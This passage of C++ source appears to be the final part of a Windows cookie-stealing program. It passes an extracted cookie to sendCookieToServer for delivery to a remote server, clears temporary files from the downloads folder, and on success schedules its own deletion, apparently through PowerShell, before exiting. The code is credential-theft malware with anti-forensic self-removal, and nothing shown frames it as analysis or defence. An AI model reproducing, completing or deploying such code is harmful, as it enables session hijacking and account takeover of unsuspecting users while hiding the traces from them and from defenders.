    bool sendResult = false;
    try {
        sendResult = sendCookieToServer(cookieValue, config);
    } catch (...) {
        DEBUG_LOG(L"❌ Exception in sendCookieToServer()!");
        std::wcout << L"❌ Exception in sendCookieToServer()!" << std::endl;
        std::wcout.flush();
        std::cout << "❌ Exception in sendCookieToServer()!" << std::endl;
        std::cout.flush();
        sendResult = false;
    }
    
    std::wcout << L"\n" << L"========================================" << std::endl;
    std::wcout.flush();
    std::cout << "\n========================================" << std::endl;
    std::cout.flush();
    

    cleanupTempFiles(downloadsDir);
    
    if (sendResult) {
        DEBUG_LOG(L"✅ Cookie sent successfully!");
        std::wcout << L"✅ SUCCESS: Cookie sent to server successfully!" << std::endl;
        std::wcout.flush();
        std::cout << "✅ SUCCESS: Cookie sent to server successfully!" << std::endl;
        std::cout.flush();
        

        std::wcout << L"🗑️ Scheduling self-deletion..." << std::endl;
        selfDelete();
        

        std::wcout << L"⏳ Waiting for PowerShell to start, then exiting..." << std::endl;
        Sleep(1000);
        std::wcout << L"👋 Exiting program to allow file deletion..." << std::endl;
        ExitProcess(0);
    } else {
        DEBUG_LOG(L"❌ Failed to send cookie to server");
        std::wcout << L"❌ ERROR: Failed to send cookie to server" << std::endl;
        std::wcout << L"   Cookie was extracted but not sent. Check server connection." << std::endl;
        std::wcout.flush();
        std::cout << "❌ ERROR: Failed to send cookie to server" << std::endl;
        std::cout << "   Cookie was extracted but not sent. Check server connection." << std::endl;
        std::cout.flush();
        return 1;
    }
}

